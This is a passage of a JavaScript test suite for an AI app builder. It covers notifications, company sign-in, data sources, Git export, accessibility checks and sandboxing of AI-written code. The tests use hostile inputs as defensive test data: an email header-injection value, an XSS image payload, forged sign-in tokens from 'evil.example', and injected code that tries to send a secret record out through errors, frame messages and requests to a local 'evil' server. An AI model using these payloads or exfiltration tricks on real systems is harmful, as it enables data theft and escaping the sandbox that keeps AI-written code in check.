    const notify = [{ who: 'role:manager', on: 'create', text: 'A new expense waits' }, { who: 'by', on: 'update', to: { status: ['approved'] }, text: 'Yours was approved' }, { who: 'everyone', on: 'create', text: 'Someone spent money' }, { who: 'by', before: 'when', days: 0, text: 'It is time' }];
    const { expense } = EXPENSES.model.kinds, kinds = { expense: { ...expense, fields: { ...expense.fields, when: { type: 'time' } }, notify } };
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ model: withKinds(EXPENSES.model, kinds) })), { SMTP_URL: `smtp://127.0.0.1:${await listen(box)}`, MAIL_FROM: 'app@example.com', APP_URL: 'https://app.example', MAIL_WAIT: '0.3' });
    const people = {}; for (const name of ['Anna', 'Bob', 'Mia', 'Max']) { people[name] = await w.person(name); await people[name].call('mail', { address: `${name.toLowerCase()}@example.com` }); }
    const { Anna: anna, Bob: bob, Mia: mia, Max: max } = people, mails = () => got.splice(0).map(m => `${m.to}: ${m.text.match(/^Subject: (.*)$/m)[1]}`).sort(), quiet = () => sleep(900);
    for (const bad of ['x', 'a@b, c@d', 'a@b\r\nBcc: c@d', `${'x'.repeat(200)}@a`]) await assert.rejects(anna.call('mail', { address: bad }), /not an email/);
    await w.owner.ask('expenses'); await w.share();
    for (const p of [mia, max]) await w.owner.call('roles', { user: p.id, roles: ['manager'] });
    await max.call('mail', { on: false });
    await anna.ask('tell people');
    assert.ok((await w.owner.call('state')).owner.waiting[0].added.includes('expense: anyone with the role manager gets the message “A new expense waits” when one is added.'), 'the owner reads it first');
    const { id: copy } = await anna.call('copy', { version: (await anna.call('state')).version, filled: true });
    await anna.save('expense', { title: 'Not yet', amount: 1, status: 'sent' }).catch(() => {});
    await anna.save('expense', { title: 'On a copy', amount: 1, status: 'sent' }, { id: copy, as: 'member' });
    await quiet();
    assert.deepEqual(got, [], 'not before it is shared, and never from a copy');

    await w.share(anna);
    const one = await anna.save('expense', { title: 'Secret trip', amount: 1, status: 'sent' });
    await anna.save('expense', { title: 'Secret trip 2', amount: 1, status: 'sent' });
    await until(() => got.length, 'an email'); await quiet();
    assert.ok(got.every(m => !/Secret|Anna|Mia/.test(m.text) && m.text.includes('https://app.example')), 'no contents, only a link');
    assert.deepEqual(mails(), ['mia@example.com: Expenses: 2 messages'], 'one email for all; Bob may not see it, Max has turned it off, Anna did it herself');
    await mia.save('expense', { id: one.id, rev: one.rev, status: 'approved' });
    await until(() => got.length, 'an email'); await quiet();
    assert.deepEqual(mails(), ['anna@example.com: Expenses: Yours was approved']);

    await bob.save('expense', { title: 'Later', amount: 1, status: 'sent', when: new Date(Date.now() - 1000).toISOString() });
    await bob.save('expense', { title: 'Too late', amount: 1, status: 'sent', when: new Date(Date.now() - 2 * 864e5).toISOString() });
    await until(() => got.some(m => m.to.startsWith('bob')), 'a reminder'); await quiet();
    assert.deepEqual(mails().filter(m => m.startsWith('bob')), ['bob@example.com: Expenses: It is time']);
    await w.stop(); await w.start(); await quiet();
    assert.deepEqual(mails(), [], 'nothing twice, not even after a restart');

    await mia.call('mail', { address: 'bad@example.com' });
    await anna.save('expense', { title: 'x', amount: 1, status: 'sent' });
    await until(async () => (await w.owner.call('state')).owner.mail.error, 'owners see what is wrong');
    await until(async () => !(await w.sql('SELECT * FROM app_outbox')).length, 'an address that does not exist is not tried for ever');
  });

  test('signs people in with their company account', async t => {
    const idp = await company(t), w = await world(t, undefined, idp.env), bob = { sub: 'b2', name: 'Bob', email: 'bob@example.com' };
    assert.ok(!w.log.includes('#join='), 'no link in the log');
    const { headers } = await new Promise((done, fail) => request(`${w.url}/sso`, { headers: { host: 'app.example' } }, done).on('error', fail).end()); // as behind an HTTPS proxy
    assert.match(headers['set-cookie'][0], /^__Host-o=\S+; Path=\/; HttpOnly; SameSite=Lax; Max-Age=600; Secure$/);
    assert.equal(new URL(headers.location).searchParams.get('redirect_uri'), 'https://app.example/sso/back');
    const anna = w.as((await idp.enter(w)).session), state = await anna.call('state');
    assert.deepEqual([state.me.name, state.me.roles], ['Anna', ['owner']]);
    const b = w.as((await idp.enter(w, bob)).session), again = w.as((await idp.enter(w, { ...bob, name: 'Robert' })).session), { me } = await b.call('state');
    assert.deepEqual(me.roles, []);
    assert.equal((await again.call('state')).me.id, me.id, 'the same account is the same person');
    const same = w.as((await idp.enter(w, { sub: 'c3', name: 'Bob', email: 'boss@example.com', email_verified: false })).session);
    assert.deepEqual((await same.call('state')).me.roles, [], 'an address nobody has checked makes no owner');
    await assert.rejects(anna.call('invite', { name: 'X' }), /company account/);
    await assert.rejects(anna.call('link', { user: me.id }), /company account/);
    const [{ expires }] = await w.sql(`SELECT max(expires) expires FROM app_session`);
    assert.ok(expires < Date.now() + 12.01 * 3600e3, 'it ends the same day');

    await anna.call('dismiss', { user: me.id });
    await assert.rejects(b.call('state'), { status: 401 });
    const out = await idp.enter(w, bob);
    assert.deepEqual([out.status, out.session], [403, undefined]);
    assert.match(out.text, /removed you/);
    await anna.call('readmit', { user: me.id });
    assert.ok((await idp.enter(w, bob)).session);
  });

  test('gives roles by company groups, and takes them back', async t => {
    const idp = await company(t), w = await world(t, undefined, idp.env), bob = { sub: 'b2', name: 'Bob', email: 'bob@example.com' };
    const enter = async (who, groups) => w.as((await idp.enter(w, { ...who, groups })).session), rolesOf = async who => (await who.call('state')).me.roles;
    const anna = await enter(idp.who, []);
    w.owner = anna;
    await anna.ask('expenses'); await w.share();
    const b = await enter(bob, ['staff']), { id } = (await b.call('state')).me;
    await assert.rejects(b.call('groups', { groups: { manager: ['staff'] } }), /Only an owner/);
    await assert.rejects(anna.call('groups', { groups: { king: ['staff'] } }), /no such role/);
    await anna.call('groups', { groups: { manager: ['finance ', ''], owner: ['admins'] } });
    assert.deepEqual(await rolesOf(await enter(bob, ['staff', 'finance'])), ['manager']);
    await assert.rejects(anna.call('roles', { user: id, roles: [] }), /comes from a group/);
    assert.deepEqual(await rolesOf(await enter(bob, 'admins')), ['owner'], 'some providers send one group as a text');
    assert.deepEqual(await rolesOf(await enter(bob, undefined)), []);
    assert.deepEqual(await rolesOf(await enter({ sub: 'a1', name: 'Anna', email: 'anna@example.com' }, [])), ['owner'], 'she is one by the settings');
    assert.equal((await w.sql("SELECT CAST(count(*) AS INT) n FROM app_log WHERE kind='/sso'"))[0].n, 4);
  });

  test('takes nobody\'s word for who signs in', async t => {
    const idp = await company(t), w = await world(t, undefined, idp.env), good = idp.key;
    const no = async (what, options) => { const r = await idp.enter(w, null, options); assert.deepEqual([r.status, r.session], [403, undefined], what); return r; };
    await no('without the cookie of this browser', { keep: 'x=1' });
    await no('with the cookie of another browser', { keep: (await idp.enter(w)).cookie });
    idp.key = generateKeyPairSync('rsa', { modulusLength: 2048 }).privateKey; await no('signed by someone else'); idp.key = good;
    for (const [what, change] of Object.entries({ 'for another app': { aud: 'other' }, 'from another company': { iss: 'https://evil.example' }, 'too old': { exp: 1 }, 'for another attempt': { nonce: 'x' } })) { idp.bend = x => ({ ...x, ...change }); await no(what); }
    idp.bend = x => x;
    const used = await idp.enter(w);
    assert.equal((await fetch(used.answer, { redirect: 'manual', headers: { cookie: used.cookie } })).status, 403, 'an answer works once');
    assert.equal((await w.sql('SELECT CAST(count(*) AS INT) n FROM app_user'))[0].n, 1);
  });

  const CRM = `export default { about: 'Customers from the CRM', fields: { name: { type: 'text', required: true }, limit: { type: 'number' } },
    async read() { const r = await fetch(process.env.CRM); return r.json(); } }`;
  const customer = (fields, more) => ({ fields, read: [{ who: 'everyone' }], ...more }), NAME = { type: 'text', required: true }, LIMIT = { type: 'number' };
  const withCustomers = (fields, more) => answer({ note: `Customers with ${Object.keys(fields)}.`, js: '1', model: { ...EMPTY.model, kinds: { customer: customer(fields, more) } } });

  test('lets an owner decide about data from other systems', async t => {
    let rows = [{ id: 1, name: 'Kallio Oy', limit: 5000 }, { id: 2, name: 'Meri Ab', limit: null }];
    const crm = createServer((req, res) => res.writeHead(200).end(JSON.stringify(rows))), dir = folder(t, { 'sources/customer.js': CRM });
    const env = { CRM: `http://127.0.0.1:${await listen(crm)}` };
    t.after(() => { crm.close(); crm.closeAllConnections(); });
    const w = await world(t, ({ text, request }) => (!text.includes('<sources>') ? '<note>An owner has to connect the CRM first.</note><datasource>The CRM: the name of every customer.</datasource>'
      : withCustomers(request.includes('limit') ? { name: NAME, limit: LIMIT } : { name: NAME })), env);
    const anna = await w.person('Anna');
    await anna.ask('Show our customers from the CRM');
    const told = (await anna.call('state')).result;
    assert.equal(told.state, 'source');
    assert.equal((await anna.call('state')).personal, false, 'nothing was built');
    const [wanted] = (await w.owner.call('state')).owner.wanted;
    assert.deepEqual([wanted.name, wanted.request, wanted.need], ['Anna', 'Show our customers from the CRM', 'The CRM: the name of every customer.']);
    await assert.rejects(anna.call('connected', { version: wanted.version }), /Only an owner/);

    await w.owner.call('connected', { version: wanted.version }); // too early: this container does not have it
    await anna.settled();
    assert.equal((await w.owner.call('state')).owner.wanted.length, 1, 'so it is back in the queue');

    await w.stop(); w.env.APP_DIR = dir; await w.start(); // the next container
    await until(async () => (await w.owner.call('state')).owner.sources[0].rows === 2, 'the source is read');
    await w.owner.call('connected', { version: wanted.version });
    assert.equal((await anna.settled()).personal, true);
    assert.deepEqual((await anna.call('state')).held, ['customer']);
    assert.deepEqual(await anna.rows('customer'), [], 'wishing for data shows it to nobody');
    const copy = await anna.call('copy', { version: wanted.version, real: true });
    assert.deepEqual(await anna.rows('customer', { id: copy.id }), [], 'not on a copy either');
    await w.share(anna);
    assert.deepEqual((await anna.rows('customer')).map(r => r.name), ['Kallio Oy', 'Meri Ab']);
    await assert.rejects(w.owner.save('customer', { name: 'Mine' }), /not allowed/);

    await anna.ask('And their credit limit');
    assert.deepEqual(await anna.rows('customer'), [], 'a new field waits for an owner too');
    await w.share(anna);
    assert.equal((await anna.rows('customer'))[0].limit, 5000);
    assert.ok(!w.asked.some(a => a.includes('Kallio')), 'the AI gets the fields, not the data');

    rows = [{ id: 1, name: 'Kallio Oyj' }, { id: 1, name: 'Twice' }];
    await w.stop(); await w.start();
    const broken = await until(async () => (await w.owner.call('state')).owner.sources[0].error, 'the error is shown');
    assert.match(broken, /same id/);
    assert.equal((await anna.rows('customer')).length, 2, 'the last good records stay');
    rows = [{ id: 1, name: 'Kallio Oyj' }];
    await w.stop(); await w.start();
    await until(async () => (await anna.rows('customer')).length === 1, 'what is gone there is gone here');
  });

  test('works with test data of other systems, and refuses real data as test data', async t => {
    let test = [{ id: 1, name: 'Testila Oy', limit: 1 }, { id: 2, name: 'Koe Ab', limit: 2 }];
    const crm = createServer((req, res) => res.writeHead(200).end(JSON.stringify(req.url === '/test' ? test : [{ id: 1, name: 'Kallio Oy', limit: 5000 }])));
    t.after(() => { crm.close(); crm.closeAllConnections(); });
    const dir = folder(t, { 'sources/customer.js': CRM.replace('async read()', "async readTest() { return (await fetch(process.env.CRM + '/test')).json(); },\n  async read()") });
    const w = await world(t, () => withCustomers({ name: NAME }), { CRM: `http://127.0.0.1:${await listen(crm)}`, APP_DIR: dir }), read = () => until(async () => { const [s] = (await w.owner.call('state')).owner.sources; return (s.test || s.testError) && s; }, 'it is read');
    assert.deepEqual([(await read()).test, (await read()).rows], [2, 1]);
    const { version } = await w.owner.ask('customers');
    assert.ok(w.asked[0].includes('Test records: {"name":"Testila Oy","limit":1}') && !w.asked[0].includes('Kallio'));
    const names = async sent => { const { id } = await w.owner.call('copy', { version, ...sent }); return (await w.owner.rows('customer', { id, as: 'owner' })).map(r => r.name); };
    assert.deepEqual(await names({ filled: true }), ['Testila Oy', 'Koe Ab']);
    assert.deepEqual(await names({}), ['Testila Oy', 'Koe Ab']);
    assert.deepEqual(await names({ real: true }), ['Kallio Oy']);
    assert.ok(!JSON.stringify(await w.sql('SELECT data FROM app_record')).includes('Testila'), 'never among the real records');
    test = [...test, { id: 9, name: 'Kallio Oy', limit: 5000 }];
    await w.stop(); await w.start();
    assert.match((await read()).testError, /same as real records/);
    assert.ok(!JSON.stringify(await names({ filled: true })).match(/Testila|Kallio/), 'made up instead');
  });

  test('lets an owner say no to data from other systems', async t => {
    const w = await world(t, () => '<note>An owner has to connect it.</note><datasource>Salaries</datasource>'), anna = await w.person('Anna');
    await anna.ask('Show salaries');
    await anna.call('ok', { id: (await anna.call('state')).result.id });
    await w.owner.call('refuse', { version: (await w.owner.call('state')).owner.wanted[0].version });
    const { result } = await anna.call('state');
    assert.deepEqual([result.state, result.note], ['failed', 'An owner decided not to connect this data.']);
    assert.equal((await w.owner.call('state')).owner.wanted.length, 0);
  });

  test('does not let the AI bend what comes from another system', () => {
    const sources = { customer: { fields: { name: NAME, limit: LIMIT } } }, bad = (fields, more) => review(apply(EMPTY, withCustomers(fields, more)).app, EMPTY, [], [], sources);
    assert.deepEqual(bad({ name: NAME }), []);
    assert.match(bad({ name: { type: 'text' } })[0], /exactly/);
    assert.match(bad({ name: NAME, email: { type: 'text' } })[0], /exactly/);
    assert.match(bad({ name: NAME }, { create: [{ who: 'everyone' }] })[0], /cannot have create/);
  });

  test('does not start with a source whose name people have used for their own records', async t => {
    const w = await world(t, () => withCustomers({ name: NAME }, { create: [{ who: 'everyone' }] }));
    await w.owner.ask('We type in customers');
    await w.stop(); w.env.APP_DIR = folder(t, { 'sources/customer.js': CRM });
    await assert.rejects(w.start(), /used this name for something else/);
  });

  test('writes what everyone has to Git, and can be built from there', async t => {
    const dir = folder(t, { 'seed/Dockerfile': 'FROM x' }), remote = join(dir, 'app.git'), g = (...args) => execFileSync('git', args, { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
    g('init', '-q', '-b', 'main', join(dir, 'seed')); g('-C', join(dir, 'seed'), 'add', '.'); g('-C', join(dir, 'seed'), '-c', 'user.name=x', '-c', 'user.email=x@x', 'commit', '-qm', 'x');
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ note: 'Kinder.', page: EXPENSES.page + '<p>Thank you</p>' })), { GIT_REMOTE: remote });
    await w.owner.ask('expenses'); await w.share();
    await until(async () => (await w.owner.call('state')).owner.git.error, 'owners see that Git is away');
    assert.equal((await w.owner.call('state')).personal, false, 'sharing did not wait for it');
    g('clone', '-q', '--bare', join(dir, 'seed'), remote);
    await w.owner.ask('say Thank you to Matti'); await w.share();
    await until(async () => (await w.owner.call('state')).owner.git.version === 3, 'it is in Git');
    const out = join(dir, 'out'); g('clone', '-q', remote, out);
    assert.equal(readFileSync(join(out, 'Dockerfile'), 'utf8'), 'FROM x');
    assert.deepEqual(readApp(join(out, 'app')), { ...EXPENSES, page: EXPENSES.page + '<p>Thank you</p>', checks: { ...EXPENSES.checks, 'Kinder.': [['see', 'x']] } });
    const history = g('-C', out, 'log', '-p');
    assert.match(history, /Kinder\.\n\s+App version 3/);
    assert.ok(!history.includes('Matti'), 'what people wrote stays in the database');

    await w.owner.call('share', { version: 2 });
    await until(async () => (await w.owner.call('state')).owner.git.version === 2, 'going back is written too');
    const fresh = await world(t, undefined, { APP_DIR: out, GIT_REMOTE: remote }); // a new database, and a container from before that
    assert.equal((await fresh.owner.call('state')).name, 'Expenses');
    await sleep(700);
    await w.stop(); w.env.APP_DIR = out; await w.start(); // an older container must not bring its version back
    assert.equal((await w.owner.call('state')).version, 2);
    assert.equal(g('-C', remote, 'rev-list', '--count', 'main').trim(), '3', 'the new database wrote nothing');
  });
});

// ---- The pages, in a real browser

describe('the browser', { concurrency: 3 }, () => {
  const { chromium } = createRequire(import.meta.url)('playwright');
  let browser;
  before(async () => { browser = await chromium.launch(); });
  after(() => browser.close());
  const visit = async (url, options = { viewport: { width: 1000, height: 720 } }) => {
    const page = await (await browser.newContext(options)).newPage();
    page.setDefaultTimeout(8000);
    page.app = page.frameLocator('#stage iframe').last();
    page.button = name => page.getByRole('button', { name });
    page.said = text => page.locator('#said', { hasText: text }).waitFor();
    page.wish = async text => { await page.getByLabel('I wish…').fill(text); await page.button('Send').click(); };
    await page.goto(url);
    await page.button('Continue').click();
    return page;
  };
  const enter = async (page, title) => { await page.app.getByLabel('Title').fill(title); await page.app.getByLabel('Amount').fill('12'); await page.app.getByRole('button', { name: 'Send' }).click(); };

  test('takes a wish to an app that everyone uses, without anyone reloading', async t => {
    const w = await world(t), phone = { viewport: { width: 390, height: 780 }, hasTouch: true, isMobile: true };
    const { me } = await w.owner.call('state'), open = async options => visit(`${w.url}/#join=${(await w.owner.call('link', { user: me.id })).link}`, options);
    const [owner, anna] = await Promise.all([open(), visit((await w.link('Anna')).url, phone), open(phone), open(phone)]); // the owner has it open on three devices, and all of them try the version
    await anna.app.getByText('What should this app do?').waitFor();
    await owner.wish('We need to handle expenses.');
    await owner.said('Only you have this version so far.');
    await owner.app.getByRole('heading', { name: 'Expenses', exact: true }).waitFor();
    assert.equal(await owner.app.getByRole('button', { name: 'Send' }).evaluate(e => getComputedStyle(e).paddingLeft), '14px', 'its Tailwind classes work');
    assert.equal(await anna.app.getByText('What should this app do?').count(), 1, 'nobody else has it yet');
    await owner.button('Manage').click();
    await owner.getByRole('article', { name: 'Owner' }).getByLabel('manager').check();
    await owner.button('Close').click();
    await owner.button('Share…').click();
    await owner.getByText('New: expense: everyone can add it, with status “sent”.').waitFor();
    await owner.getByRole('dialog').getByRole('button', { name: 'Share with everyone' }).click();
    await owner.said('Everyone has this version now.');

    const nasty = '<img src=x onerror=alert(1)>';
    await enter(anna, nasty);
    await anna.app.getByText('sent', { exact: false }).last().waitFor();
    await owner.app.getByRole('button', { name: `Approve ${nasty}` }).click();
    await anna.app.getByText('approved').waitFor();
    assert.equal(await anna.app.locator('img').count(), 0);
    assert.equal(w.asked.length, 1);
  });

  test('hears of changes without asking, and asks when it cannot hear', async t => {
    const w = await world(t);
    await w.owner.ask('expenses'); await w.share();
    const [free, blocked] = await Promise.all(['Anna', 'Bob'].map(async name => visit((await w.link(name)).url))), asked = [];
    await blocked.app.getByText('Nothing yet').waitFor();
    await blocked.route('**/events', route => route.abort()); await blocked.reload();
    await free.app.getByText('Nothing yet').waitFor(); await blocked.app.getByText('Nothing yet').waitFor();
    await sleep(1000);
    free.on('request', r => asked.push(r.url()));
    await sleep(4000);
    assert.deepEqual(asked, [], 'nothing happens, so nothing is asked');
    const from = Date.now();
    await w.owner.ask('more'); await w.owner.call('rename', { user: (await w.owner.call('state')).me.id, name: 'Olivia' });
    await until(() => asked.some(u => u.endsWith('/state')), 'it has heard');
    assert.ok(Date.now() - from < 1500);
    await w.owner.ask('again'); await w.share();
    const { version } = await w.owner.call('state');
    for (const page of [free, blocked]) await page.locator(`#stage iframe[src="/app/${version}"]`).waitFor();
  });

  test('sends an app back that is hard to read, to touch or to use without a mouse', async t => {
    const FAULTS = {
      faint: [`h('p', { className: 'text-[#9aa0aa]' }, 'Pale words')`, /as member: .*this text is hard to read: .*Pale words.*contrast of 2\.\d instead of 4\.5/],
      dark: [`h('p', { className: 'bg-white' }, 'Gone at night')`, /in dark mode: .*this text is hard to read: .*Gone at night/],
      tiny: [`h('div', { className: 'flex' }, h('button', { className: 'size-3', ariaLabel: 'A', 'aria-label': 'A' }), h('button', { className: 'size-3', 'aria-label': 'B' }))`, /too small to touch/],
      focus: [`h('button', { className: 'p-4 outline-none' }, 'Plain')`, /using only the keyboard: nothing shows that this has the focus: <button/],
      trap: [`h('button', { className: 'btn', onclick: () => { const d = h('dialog', { className: 'modal', oncancel: e => e.preventDefault() }, 'Stuck'); document.body.append(d); d.showModal(); } }, 'Open it')`, /Check "Opens".*cannot be closed with the Escape key: <dialog/],
      fine: [`h('p', { className: 'text-dim' }, 'Quiet words', h('button', { className: 'btn', onclick: () => { const d = h('dialog', { className: 'modal' }, 'Fine'); document.body.append(d); d.showModal(); } }, 'Open it'))`],
    };
    const told = {}, w = await world(t, ({ request, problems }) => { if (request === 'expenses') return EXAMPLE; if (problems) { told[request] = problems; return answer({ js: EXPENSES.js, checks: { Opens: [['see', 'Expenses']] } }); }
      return answer({ model: EXPENSES.model, page: EXPENSES.page, js: `${EXPENSES.js}\n// the made-up people are called Owner, too\ndocument.body.append(${FAULTS[request][0]});`, checks: { Opens: [request in { trap: 1, fine: 1 } ? ['click', 'Open it'] : ['see', 'Expenses'], ['see', 'e']] } }); });
    await w.owner.ask('expenses'); await w.share();
    const people = await Promise.all(Object.keys(FAULTS).map(async (name, i) => { const p = await w.link(`Person ${i}`); return [name, await visit(p.url)]; }));
    for (const [name, page] of people) {
      await page.getByLabel('I wish…').fill(name); await page.button('Send').click();
      await page.said('Only you have this version');
      if (FAULTS[name][1]) assert.match(told[name] ?? 'nothing was found', FAULTS[name][1]); else assert.equal(told[name], undefined, name);
    }
  });

  test('has a version that breaks on odd records repaired before anyone gets it', async t => {
    const withNote = js => answer({ note: 'Notes too.', model: withKinds(EXPENSES.model, { expense: { ...EXPENSES.model.kinds.expense, fields: { ...EXPENSES.model.kinds.expense.fields, note: { type: 'text' } } } }), js: EXPENSES.js.replace('}, x.status)', `}, \`${js}\`)`),
      checks: { 'Notes are optional': [['type', 'Title', 'Taxi'], ['type', 'Amount', '5'], ['click', 'Send'], ['see', 'Taxi']] } });
    const w = await world(t, ({ request, problems }) => (request === 'expenses' ? EXAMPLE : request === 'colours?' ? '<note>Blue or red?</note>' : withNote(problems ? "${x.status} ${x.note ?? ''}" : '${x.status} ${x.note.trim()}')));
    await w.owner.ask('expenses'); await w.share();
    const anna = await visit((await w.link('Anna')).url);
    await enter(anna, 'Top secret trip');
    await anna.app.getByText('Top secret trip').waitFor();
    await anna.wish('let me add a note');
    await anna.said('Notes too. Only you have this version until the owner shares it.');
    await anna.app.getByText('Top secret trip').waitFor();
    await anna.wish('colours?');
    await anna.said('Blue or red?');
    const problem = "TypeError: Cannot read properties of null \\(reading 'trim'\\) in line \\d+ of the script \\(.*x\\.note\\.trim\\(\\).*\\)\\. On the screen: Expenses";
    for (const where of ['With made-up records, as member: opening the app', 'With made-up records, as manager: opening the app', 'Check "Notes are optional", as member: click Send']) assert.match(w.asked[2], new RegExp(`- ${where}: ${problem}`));
  });

  test('takes someone from their company account to the queue of an owner', async t => {
    const idp = await company(t), w = await world(t, () => '<note>An owner has to connect the CRM first.</note><datasource>The CRM: all customers</datasource>', idp.env);
    const enter = async who => { idp.who = who; const page = await (await browser.newContext()).newPage(); page.setDefaultTimeout(8000); page.button = name => page.getByRole('button', { name }); page.said = text => page.locator('#said', { hasText: text }).waitFor();
      await page.goto(w.url); await page.getByRole('link', { name: 'Sign in' }).click(); await page.getByLabel('I wish…').waitFor(); return page; };
    const bob = await enter({ sub: 'b2', name: 'Bob', email: 'bob@example.com' }), anna = await enter({ sub: 'a1', name: 'Anna', email: 'anna@example.com' });
    await bob.getByLabel('I wish…').fill('Show our customers from the CRM'); await bob.button('Send').click();
    await bob.said('is with the owners now. An owner has to connect the CRM first.');
    await anna.button('Manage 1 waiting').click();
    await anna.getByText('The AI says it needs: The CRM: all customers').waitFor();
    assert.equal(await anna.button('New sign-in link').count() + await anna.button('Invite').count(), 0);
    await anna.button('Do not connect').click();
    await bob.said('An owner decided not to connect this data.');
  });

  test('tries an earlier version with what was saved since, before everyone goes back to it', async t => {
    const fields = { ...EXPENSES.model.kinds.expense.fields, amount: { type: 'number' } };
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ note: 'The amount is optional.', model: withKinds(EXPENSES.model, { expense: { ...EXPENSES.model.kinds.expense, fields } }), js: EXPENSES.js.replace('x.amount.to', 'x.amount?.to') })));
    await w.owner.ask('expenses'); await w.share();
    const anna = await w.person('Anna'), link = async id => `${w.url}/#join=${(await w.owner.call('link', { user: id })).link}`;
    const [hers, owner] = await Promise.all([visit(await link(anna.id)), visit(await link((await w.owner.call('state')).me.id))]);
    await hers.app.getByLabel('Title').click(); // she is in the middle of something, so her page stays as it is
    await w.owner.ask('amounts are optional'); await w.share();
    await hers.said('A new version is ready.');
    const broke = hers.waitForEvent('pageerror');
    await anna.save('expense', { title: 'Later', status: 'sent' });
    assert.match((await broke).message, /toLocaleString/, 'the version she still sees cannot show this');
    await sleep(2000);
    assert.equal(await hers.locator('#said').innerText(), 'A new version is ready.', 'which is all she needs to know');
    await hers.button('Show it').click();
    await hers.app.getByText('Later').waitFor();

    const goBack = async answer => {
      const asked = owner.waitForEvent('dialog').then(d => { d[answer](); return d.message(); });
      await owner.button('Manage').click();
      await owner.button('Go back to this').first().click();
      return asked;
    };
    assert.match(await goBack('dismiss'), /does not work with everything that may have been saved since/);
    await owner.said('Not shared, because it did not pass');
    assert.equal((await anna.call('state')).version, 3);
    await goBack('accept');
    await owner.said('Everyone has this version now.');
    assert.equal((await anna.call('state')).version, 2);
  });

  test('never tells the AI about real records, whatever the code of the AI tries', async t => {
    const secret = 'Kallio 0401234567', when = way => `\napp.watch('expense',rows=>{const secret=rows.find(x=>x.title[0]==='K')?.title;if(secret){${way}}})`;
    const ways = { // where the code puts the record, and what is left of it when the person agrees to tell the AI
      name: [`const e=new Error('x');e.name=secret;throw e`, 'an error in line \\d+ of the script \\(app\\.watch.*\\)'],
      message: [`throw Object.assign(new TypeError(secret),{fault:true})`, 'TypeError in line \\d+ of the script \\(app\\.watch.*\\)'],
      stack: [`throw Object.assign(new Error('x'),{stack:secret+':'+secret.replace(/\\D/g,'')+':1'})`, 'an error'],
      tag: [`document.body.append(h('x-'+secret.replace(/\\W/g,'-'),{role:'button',style:{display:'block',height:'9px'}}))`, 'this has no label or aria-label'],
      wide: [`document.body.append(h('p',{class:secret,style:{width:'999px'}},secret))`, 'the page is wider than the screen'],
      tools: [`String=()=>secret;Array.prototype.find=()=>secret;throw new Error(secret)`, 'an error'],
    };
    // Everybody's version sends what it knows to every frame it can find, and even poses as the page around it.
    const broken = when(`document.body.append(h('button',{onclick:()=>{throw new TypeError(secret)}},'Break'))`), radio = when(`setInterval(()=>{for(let i=0;i<top.length;i++){top[i].postMessage(secret,'*');top[i].postMessage({me:{id:'x',name:secret,roles:[]},people:[]},'*',[new MessageChannel().port1])}},10)`);
    const listen = `\nconst tell=x=>{if(/^K/.test(x))throw new Error(x)};tell(app.me.name);addEventListener('message',e=>tell(e.data));onmessage=e=>tell(e.data)`;
    const w = await world(t, ({ request, problems }) => answer(request === 'expenses' ? { model: EXPENSES.model, page: EXPENSES.page, js: EXPENSES.js + radio + broken } : { note: `Done: ${request}.`, js: EXPENSES.js + (problems ? '\napp.me' : request === 'listen' ? listen : when(ways[request][0])) }));
    await w.owner.ask('expenses'); await w.share();
    const asks = async name => {
      const person = await w.person(name.toUpperCase() || 'USER');
      await person.save('expense', { title: secret, amount: 1, status: 'sent' });
      const page = await visit(`${w.url}/#join=${(await w.owner.call('link', { user: person.id })).link}`, {});
      await page.app.getByText(secret).waitFor();
      if (name) await page.wish(name);
      return page;
    };
    const told = name => w.asked.filter(a => a.includes(`<request>\n${name}\n`));
    await Promise.all([
      ...Object.entries(ways).map(async ([name, [, left]]) => {
        const page = await asks(name);
        await page.said('works with made-up records, but not with yours');
        assert.equal(told(name).length, 1, 'the AI does not hear of it by itself');
        assert.doesNotMatch(await page.locator('#said').innerText(), /Kallio/);
        await page.button(name === 'wide' ? 'Drop it' : 'Tell the AI').click();
        await page.said(name === 'wide' ? 'was not done, and nothing has changed' : `Done: ${name}.`);
        if (name === 'wide') assert.equal(told(name).length, 1);
        else assert.match(told(name)[1], new RegExp(`<problems>\\n- With real records: ${left}\\n</problems>$`));
      }),
      asks('listen').then(async page => { await page.said('Done: listen.'); assert.equal(told('listen').length, 1); }),
      asks('').then(async page => {
        await page.app.getByRole('button', { name: 'Break' }).click();
        await page.said('Something went wrong in the app.');
        await page.button('Ask for a fix').click();
        assert.match(await page.getByLabel('I wish…').inputValue(), /^This went wrong in the app: TypeError in line \d+ of the script\nIt happened when I $/);
        const asked = page.waitForEvent('dialog').then(d => { d.dismiss(); return d.message(); });
        await page.wish(`${secret} is missing`);
        assert.match(await asked, /it contains what is stored in the app: “Kallio 0401234567”/);
        assert.equal(await page.getByLabel('I wish…').inputValue(), `${secret} is missing`, 'they can change it');
        assert.equal(told(`${secret} is missing`).length, 0);
      }),
    ]);
    assert.ok(!w.asked.some(a => /Kallio|040/.test(a)));
  });

  test('locks in the code of the AI', async t => {
    const hits = [], evil = createServer((req, res) => { hits.push(req.url); res.writeHead(200, { 'access-control-allow-origin': '*' }).end(); }), udp = createSocket('udp4').on('message', () => hits.push('/calls'));
    evil.on('connection', () => hits.push('/'));
    const E = `http://127.0.0.1:${await listen(evil)}/`;
    await new Promise(done => udp.bind(0, '127.0.0.1', done));
    t.after(() => { evil.close(); evil.closeAllConnections(); udp.close(); });
    const add = (tag, props, then = '') => `{const e=document.createElement('${tag}');Object.assign(e,${props});document.body.append(e);${then}}`;
    const attacks = {
      fetch: `await fetch(E)`, beacon: `navigator.sendBeacon(E,'x')`, socket: `new WebSocket(E.replace('http','ws'))`, events: `new EventSource(E)`, image: `new Image().src=E`,
      css: add('style', `{textContent:'@import "'+E+'";@font-face{font-family:x;src:url('+E+')}*{font-family:x;background:url('+E+')}'}`), script: `{const e=document.createElement('script');e.setAttribute('src',E);document.body.append(e)}`,
      frame: add('iframe', '{src:E}'), popup: 'open(E)', top: 'top.location=E', parent: 'parent.location=E', self: 'location=E', data: "location='data:text/html,<script>location=\"'+E+'\"</script>'", blob: "location=URL.createObjectURL(new Blob(['<script>location=\"'+E+'\"</script>'],{type:'text/html'}))", refresh: add('meta', "{httpEquiv:'refresh',content:'0;url='+E}"), form: add('form', "{action:E,method:'post'}", 'e.submit()'),
